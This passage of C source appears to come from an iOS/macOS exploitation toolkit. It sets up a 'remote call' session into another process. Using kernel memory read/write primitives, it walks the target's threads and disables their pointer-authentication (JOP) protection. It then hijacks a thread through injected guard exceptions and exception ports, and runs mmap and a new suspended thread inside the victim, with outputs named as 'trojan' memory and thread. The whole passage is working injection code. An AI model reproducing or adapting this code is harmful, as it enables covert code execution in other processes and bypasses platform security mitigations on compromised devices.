            (void *(*)(void *))dummyFunc, NULL) != 0 || !dummyThread) {
        printf("[TRC] init: dummy thread create failed\n");
        if (failureOut) *failureOut = RemoteCallInitFailureLocalThread;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    s->dummyThread = dummyThread;
    s->dummyMach = pthread_mach_thread_np(dummyThread);
    uint64_t selfTask = task_self();
    s->dummyAddr = s->dummyMach ?
        task_get_ipc_port_kobject(selfTask, s->dummyMach) : 0;
    s->dummyTro = s->dummyAddr ? ts_tro_of(s->dummyAddr) : 0;
    mach_port_t threadSelf = mach_thread_self();
    s->selfAddr = threadSelf ?
        task_get_ipc_port_kobject(selfTask, threadSelf) : 0;
    s->selfCtid = s->selfAddr ? ts_kread32(s->selfAddr + off_thread_ctid) : 0;
    if (threadSelf != MACH_PORT_NULL)
        mach_port_deallocate(mach_task_self(), threadSelf);
    if (!ts_is_kptr(s->dummyAddr) || !s->dummyTro ||
        !ts_is_kptr(s->selfAddr) || !s->selfCtid) {
        printf("[TRC] init: dummy/self thread resolution failed dummy=%#llx "
               "tro=%#llx self=%#llx ctid=%#x\n",
               (unsigned long long)s->dummyAddr,
               (unsigned long long)s->dummyTro,
               (unsigned long long)s->selfAddr, s->selfCtid);
        if (failureOut) *failureOut = RemoteCallInitFailureLocalThread;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    printf("[TRC] init: dummy=%#llx dummyTro=%#llx self=%#llx ctid=%#x\n",
           (unsigned long long)s->dummyAddr, (unsigned long long)s->dummyTro,
           (unsigned long long)s->selfAddr, s->selfCtid);

    // Pick a runnable target thread with a valid kstack; prefer the active
    // CPU thread. Fall back to any thread of the target task if the state
    // encoding differs, so a build-specific state bit can't make init fail
    // before we even try the guard trap.
    uint64_t firstThread = 0;
    if (!ts_kread_ptr(s->task + off_task_threads_next, &firstThread) ||
        !ts_is_kptr(firstThread)) {
        printf("[TRC] init: failed to read task threads list\n");
        if (failureOut) *failureOut = RemoteCallInitFailureNoTargetThreads;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    uint64_t activeCands[8]; int activeN = 0;
    uint64_t runCands[8]; int runN = 0;
    uint64_t waitCands[4]; int waitN = 0;
    uint64_t fallbackCands[4]; int fallbackN = 0;
    uint64_t scan = firstThread;
    for (int i = 0; i < 64 && ts_is_kptr(scan); i++) {
        uint64_t tro = ts_tro_of(scan);
        if (tro) {
            uint64_t ttask = 0;
            if (ts_kread_ptr(tro + off_thread_ro_tro_task, &ttask) &&
                ttask == s->task) {
                uint64_t stateQ = 0;
                bool stateOk = ts_read64(scan + 0x1f0ULL, &stateQ);
                uint32_t tstate = (uint32_t)stateQ;
                uint64_t kstack = 0;
                bool kstackOk = ts_thread_kstack_checked(scan, &kstack);
                if (kstackOk && kstack == 0) {
                    for (int r = 0; r < 4; r++) {
                        usleep(1000);
                        kstackOk = ts_thread_kstack_checked(scan, &kstack);
                        if (!kstackOk || kstack != 0) break;
                    }
                }
                uint64_t cpu = 0, active = 0;
                if (ts_kread_ptr(scan + 0x1b8ULL, &cpu) && ts_is_kptr(cpu))
                    (void)ts_read64(cpu + 0x30ULL, &active);
                bool kstackValid = kstackOk && ts_is_kptr(kstack);
                bool runnable = stateOk && (tstate & 0x04) &&
                    !(tstate & (0x01 | 0x02 | 0x08 | 0x10 | 0x20 | 0x80));
                printf("[TRC] init: thread[%d]=%#llx state=%#x kstack=%#llx "
                       "active=%#llx runnable=%d\n", i,
                       (unsigned long long)scan, tstate,
                       (unsigned long long)kstack,
                       (unsigned long long)active, runnable ? 1 : 0);
                if (runnable) {
                    if (active == scan && activeN < 8)
                        activeCands[activeN++] = scan;
                    else if (runN < 8)
                        runCands[runN++] = scan;
                } else if (i == 0 &&
                           !(tstate & (0x02 | 0x08 | 0x10 | 0x20 | 0x80)) &&
                           waitN < 4) {
                    waitCands[waitN++] = scan;
                }
                if (kstackValid && fallbackN < 4)
                    fallbackCands[fallbackN++] = scan;
            }
        }
        uint64_t next = 0;
        if (!ts_kread_ptr(scan + off_thread_task_threads_next, &next)) break;
        if (!ts_is_kptr(next) || next == scan ||
            next == s->task + off_task_threads_next) break;
        scan = next;
    }
    uint64_t target = activeN ? activeCands[0] :
                      (runN ? runCands[0] :
                       (waitN ? waitCands[0] :
                        (fallbackN ? fallbackCands[0] : 0)));
    if (!target) {
        printf("[TRC] init: no usable target thread\n");
        if (failureOut) *failureOut = RemoteCallInitFailureNoTargetThreads;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    uint64_t targetTro = ts_tro_of(target);
    s->thread = target;
    s->tro = targetTro;
    s->origThread = target;
    s->origTro = targetTro;
    printf("[TRC] init: chosen thread=%#llx tro=%#llx activeN=%d runN=%d "
           "waitN=%d fallbackN=%d\n",
           (unsigned long long)target, (unsigned long long)targetTro,
           activeN, runN, waitN, fallbackN);
    fflush(stdout);

    if (!ts_disable_user_jop_save(target, &s->origJopOriginal, &s->origJopSaved)) {
        printf("[TRC] init: target JOP disable failed\n");
        if (failureOut) *failureOut = RemoteCallInitFailureOther;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    s->jopOriginal = s->origJopOriginal;
    s->jopSaved = s->origJopSaved;

    if (!ts_install_exception_port(s, s->exPort, target)) {
        printf("[TRC] init: setExceptionPortOnThread(target) failed\n");
        if (failureOut) *failureOut = RemoteCallInitFailureExceptionPort;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    if (!ts_inject_guard(s, target, s->task, TS_GUARD_CODE)) {
        printf("[TRC] init: guard injection(target) failed\n");
        if (failureOut) *failureOut = RemoteCallInitFailureOther;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    ExceptionMessage firstExc;
    memset(&firstExc, 0, sizeof(firstExc));
    if (!wait_exception(s->exPort, &firstExc, 10000, false)) {
        printf("[TRC] init: failed to receive first guard exception\n");
        if (failureOut) *failureOut = RemoteCallInitFailureFirstExceptionTimeout;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    if (firstExc.exception != TS_EXC_GUARD_TYPE) {
        printf("[TRC] init: unexpected first exception type=%u pc=%#llx\n",
               firstExc.exception,
               (unsigned long long)native_strip(firstExc.threadState.__pc));
        ts_statereply(&firstExc, &firstExc.threadState);
        if (failureOut) *failureOut = RemoteCallInitFailureOther;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    if (ts_task_has_thread(s->task, target)) ts_clearguard(target);
    s->original = firstExc.threadState;
    s->haveOriginal = 1;
    s->pending = firstExc;
    s->havePending = 1;
    s->active = 1;
    printf("[TRC] init: target session ready pc=%#llx sp=%#llx flags=%#x\n",
           (unsigned long long)s->original.__pc,
           (unsigned long long)s->original.__sp,
           s->original.__flags);
    fflush(stdout);

    uint64_t mmapFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "mmap");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t scratch = 0;
    if (mmapFn && memsetFn) {
        uint64_t margs[8] = { 0, PAGE_SIZE,
            VM_PROT_READ | VM_PROT_WRITE,
            MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0 };
        bool ok = false;
        uint64_t mem = ts_session_call_ex(s, mmapFn, margs, 6, 10000, &ok);
        if (ok && mem && mem != UINT64_MAX) {
            uint64_t zargs[8] = { mem, 0, PAGE_SIZE, 0, 0, 0, 0, 0 };
            (void)ts_session_call_ex(s, memsetFn, zargs, 3, 10000, &ok);
            scratch = mem;
            s->scratch = mem;
            printf("[TRC] init: scratch mmap=%#llx\n",
                   (unsigned long long)mem);
        } else {
            printf("[TRC] init: scratch mmap failed ret=%#llx ok=%d\n",
                   (unsigned long long)mem, ok ? 1 : 0);
        }
    }
    if (!scratch) {
        if (failureOut) *failureOut = RemoteCallInitFailureOther;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }

    uint64_t createFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_create_suspended_np");
    uint64_t machThreadFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_mach_thread_np");
    uint64_t resumeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "thread_resume");
    uint64_t termFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "thread_terminate");
    uint64_t startFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    bool synthOk = false;
    uint64_t synthThread = 0;
    uint64_t synthPort = 0;

    if (createFn && machThreadFn && resumeFn && startFn && scratch) {
        uint64_t before[128];
        int nbefore = ts_snapshot_threads(s->task, before, 128);
        uint64_t cargs[8] = { scratch + 0x100, 0,
                              native_strip(startFn), 0, 0, 0, 0, 0 };
        bool createOk = false;
        uint64_t cret = ts_session_call_ex(s, createFn, cargs, 4, 10000, &createOk);
        printf("[TRC] init: synthetic pthread_create ret=%#llx ok=%d before=%d\n",
               (unsigned long long)cret, createOk ? 1 : 0, nbefore);
        fflush(stdout);
        if (createOk && cret == 0) {
            synthThread = ts_find_new_thread(s->task, before, nbefore);
            bool readOk = false;
            uint64_t pthreadVal = ts_remote_read64(vmMap, scratch + 0x100, &readOk);
            if (pthreadVal && machThreadFn) {
                uint64_t pargs[8] = { pthreadVal, 0, 0, 0, 0, 0, 0, 0 };
                bool mOk = false;
                synthPort = ts_session_call_ex(s, machThreadFn, pargs, 1, 10000, &mOk);
                if (!mOk) synthPort = 0;
            }
            if (!synthThread && synthPort) {
                uint64_t kobj = task_get_ipc_port_kobject(s->task, (mach_port_t)synthPort);
                if (ts_is_kptr(kobj)) synthThread = kobj;
            }
            uint64_t synthTro = ts_tro_of(synthThread);
            printf("[TRC] init: synthetic thread=%#llx tro=%#llx port=%#llx "
                   "pthread=%#llx readOk=%d\n",
                   (unsigned long long)synthThread,
                   (unsigned long long)synthTro,
                   (unsigned long long)synthPort,
                   (unsigned long long)pthreadVal, readOk ? 1 : 0);
            fflush(stdout);

            if (ts_is_kptr(synthThread) && synthPort && synthTro &&
                ts_task_has_thread(s->task, synthThread) &&
                ts_thread_task(synthThread) == s->task) {
                bool portOk = ts_install_exception_port(s, s->exPort, synthThread);
                uint64_t synthJopOrig = 0;
                int synthJopSaved = 0;
                bool jopOk = false, guardOk = false;
                if (portOk)
                    jopOk = ts_disable_user_jop_save(synthThread,
                                                     &synthJopOrig, &synthJopSaved);
                if (jopOk)
                    guardOk = ts_inject_guard(s, synthThread, s->task, TS_GUARD_CODE);
                printf("[TRC] init: synthetic arm port=%d jop=%d guard=%d\n",
                       portOk ? 1 : 0, jopOk ? 1 : 0, guardOk ? 1 : 0);
                if (portOk && jopOk && guardOk) {
                    ExceptionMessage synthExc, origReturn;
                    memset(&synthExc, 0, sizeof(synthExc));
                    memset(&origReturn, 0, sizeof(origReturn));
                    int both = ts_resume_synthetic(s, resumeFn, synthPort,
                                                   &synthExc, &origReturn, 10000);
                    printf("[TRC] init: synthetic resume both=%d\n", both);
                    fflush(stdout);
                    if (both) {
                        if (ts_task_has_thread(s->task, synthThread))
                            ts_clearguard(synthThread);
                        if (ts_task_has_thread(s->task, s->origThread))
                            ts_clearguard(s->origThread);
                        bool restored = false;
                        if (s->havePending &&
                            ts_clear_in_mach_exception(s->origThread)) {
                            restored = ts_statereply(&s->pending, &s->original);
                            if (restored) s->havePending = 0;
                        }
                        if (restored) {
                            s->synthetic = 1;
                            s->synthPort = synthPort;
                            s->thread = synthThread;
                            s->tro = synthTro;
                            s->synthTro = synthTro;
                            s->original = synthExc.threadState;
                            s->haveOriginal = 1;
                            s->pending = synthExc;
                            s->havePending = 1;
                            s->jopOriginal = synthJopOrig;
                            s->jopSaved = synthJopSaved;
                            s->synthJopOriginal = synthJopOrig;
                            s->synthJopSaved = synthJopSaved;
                            synthOk = true;
                            printf("[TRC] init: SWITCHED to synthetic thread="
                                   "%#llx orig_pc=%#llx\n",
                                   (unsigned long long)synthThread,
                                   (unsigned long long)s->original.__pc);
                        } else {
                            printf("[TRC] init: synthetic switch: original "
                                   "thread restore FAILED\n");
                        }
                    }
                }
                if (!synthOk) {
                    ts_cleanup_synthetic_failure(s, synthThread, synthPort,
                                                 synthJopOrig, synthJopSaved,
                                                 portOk, termFn);
                }
            }
        }
    } else {
        printf("[TRC] init: synthetic thread symbols missing; using original thread\n");
    }

    if (!synthOk) {
        // Keep the original-thread session if it is still coherent (pending
        // original return fault or guard); otherwise fail closed.
        s->thread = s->origThread;
        s->tro = s->origTro;
        if (!s->havePending) {
            printf("[TRC] init: original session has no pending exception "
                   "after synthetic failure — aborting\n");
            if (failureOut) *failureOut = RemoteCallInitFailureOther;
            if (pidOut) *pidOut = targetPid;
            ts_destroy_session_internal(s, false);
            return -1;
        }
        s->synthetic = 0;
        printf("[TRC] init: using original-thread session\n");
    }

    if (failureOut) *failureOut = RemoteCallInitFailureNone;
    if (pidOut) *pidOut = targetPid;
    if (taskOut) *taskOut = s->task;
    if (vmMapOut) *vmMapOut = s->vmMap;
    if (trojanMemOut) *trojanMemOut = s->scratch;
    if (trojanThreadOut) *trojanThreadOut = s->origThread;
    if (callThreadOut) *callThreadOut = s->thread;
    printf("[TRC] init: Finished successfully synthetic=%d thread=%#llx\n",
           s->synthetic, (unsigned long long)s->thread);
    fflush(stdout);
    return 0;
}

static int ts_destroy_session_internal(ts_session_t *s, bool localOnly)
{
    if (!s) return 0;
    bool targetAlive = !localOnly && ts_task_still_alive(s->task, s->pid);
    printf("[TRC] destroy: localOnly=%d active=%d synthetic=%d targetAlive=%d "
           "thread=%#llx orig=%#llx\n",
           localOnly ? 1 : 0, s->active, s->synthetic,
           targetAlive ? 1 : 0, (unsigned long long)s->thread,
           (unsigned long long)s->origThread);
    fflush(stdout);

    if (!localOnly) {
        if (s->active && s->synthetic) {
            bool synthGone = false;
            if (s->havePending && targetAlive &&
                ts_task_has_thread(s->task, s->thread)) {
                ExceptionMessage pend = s->pending;
                s->havePending = 0;
                arm_thread_state64_internal st = pend.threadState;
                uint64_t exitFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_exit");
                st.__x[0] = 0;
                for (int i = 1; i < 8; i++) st.__x[i] = 0;
                st.__pc = native_strip(exitFn ? exitFn : TS_FAKE_LR);
                st.__lr = TS_FAKE_LR;
                st.__flags = 0;
                if (ts_clear_in_mach_exception(s->thread))
                    (void)ts_statereply(&pend, &st);
            }
            if (targetAlive && s->thread) {
                for (int i = 0; i < 100; i++) {
                    if (!ts_task_has_thread(s->task, s->thread)) {
                        synthGone = true;
                        break;
                    }
                    usleep(10000);
                }
            } else {
                synthGone = true;
            }
            printf("[TRC] destroy: synthetic exit confirmed=%d\n", synthGone ? 1 : 0);
            if (!synthGone && targetAlive &&
                ts_task_has_thread(s->task, s->thread)) {
                if (s->synthJopSaved)
                    (void)ts_write64(s->thread + TS_THREAD_MACHINE_FLAGS,
                                     s->synthJopOriginal);
                ts_clearguard(s->thread);
                (void)ts_install_exception_port(s, MACH_PORT_NULL, s->thread);
            }
            if (targetAlive && s->origThread &&
                ts_task_has_thread(s->task, s->origThread)) {
                if (s->origJopSaved)
                    (void)ts_write64(s->origThread + TS_THREAD_MACHINE_FLAGS,
                                     s->origJopOriginal);
                ts_clearguard(s->origThread);
                if (!s->origActionsCleared)
                    s->origActionsCleared =
                        ts_install_exception_port(s, MACH_PORT_NULL,
                                                  s->origThread) ? 1 : 0;
                printf("[TRC] destroy: original actions cleared=%d\n",
                       s->origActionsCleared);
            }
            if (targetAlive && s->taskGuardSaved)
                (void)restore_excguard_kill(s->task, s->taskGuardOriginal);
        } else if (s->active) {
            if (s->havePending && targetAlive &&
                ts_task_has_thread(s->task, s->thread)) {
                if (ts_clear_in_mach_exception(s->thread) &&
                    ts_statereply(&s->pending, &s->original)) {
                    s->havePending = 0;
                }
            }
            if (targetAlive && ts_task_has_thread(s->task, s->thread)) {
                if (s->jopSaved)
                    (void)ts_write64(s->thread + TS_THREAD_MACHINE_FLAGS,
                                     s->jopOriginal);
                ts_clearguard(s->thread);
                (void)ts_install_exception_port(s, MACH_PORT_NULL,
                                                s->thread);
            }
            if (targetAlive && s->taskGuardSaved)
                (void)restore_excguard_kill(s->task, s->taskGuardOriginal);
        } else {
            // Partial init failure: release any parked target thread and
            // remove our actions/JOP changes before the port dies.
            if (s->havePending && targetAlive && s->thread &&
                ts_task_has_thread(s->task, s->thread)) {
                ExceptionMessage pend = s->pending;
                s->havePending = 0;
                arm_thread_state64_internal st =
                    s->haveOriginal ? s->original : pend.threadState;
                if (ts_clear_in_mach_exception(s->thread))
                    (void)ts_statereply(&pend, &st);
            }
            if (targetAlive && s->origThread &&
                ts_task_has_thread(s->task, s->origThread)) {
                if (s->origJopSaved)
                    (void)ts_write64(s->origThread + TS_THREAD_MACHINE_FLAGS,
                                     s->origJopOriginal);
                ts_clearguard(s->origThread);
                (void)ts_install_exception_port(s, MACH_PORT_NULL,
                                                s->origThread);
            }
            if (targetAlive && s->taskGuardSaved)
                (void)restore_excguard_kill(s->task, s->taskGuardOriginal);
        }
    }

    if (s->exPort != MACH_PORT_NULL) {
        destroy_exception_port(s->exPort);
        s->exPort = MACH_PORT_NULL;
    }
    if (s->dummyThread) {
        pthread_cancel(s->dummyThread);
        s->dummyThread = NULL;
    }
    if (g_ts == s) g_ts = NULL;
    free(s);
    return 0;
}

bool trc_is_active(void)
{
    return g_ts && g_ts->active;
}

int trc_destroy_session(bool localOnly)
{
    pthread_mutex_lock(&g_ts_call_mutex);
    ts_session_t *s = g_ts;
    g_ts = NULL;
    int rc = 0;
    if (s) rc = ts_destroy_session_internal(s, localOnly);
    pthread_mutex_unlock(&g_ts_call_mutex);
    return rc;
}

uint64_t trc_call_pc(uint64_t pc, const uint64_t args[8], int timeoutMS,
                     bool *okOut)
{
    if (okOut) *okOut = false;
    if (!pc) return 0;
    pthread_mutex_lock(&g_ts_call_mutex);
    ts_session_t *s = g_ts;
    bool ok = false;
    uint64_t ret = 0;
    if (s && s->active) {
        ret = ts_session_call_ex(s, pc, args, 8, timeoutMS, &ok);
    }
    pthread_mutex_unlock(&g_ts_call_mutex);
    if (okOut) *okOut = ok;
    return ret;
}

uint64_t trc_task_addr(void)
{
    return g_ts ? g_ts->task : 0;
}

uint64_t trc_vm_map(void)
{
    return g_ts ? g_ts->vmMap : 0;
}

uint64_t trc_trojan_mem(void)
{
    return g_ts ? g_ts->scratch : 0;
}

uint64_t trc_trojan_thread(void)
{
    return g_ts ? g_ts->origThread : 0;
}

uint64_t trc_call_thread(void)
{
    return g_ts ? g_ts->thread : 0;
}

int trc_pid(void)
{
    return g_ts ? g_ts->pid : 0;
}
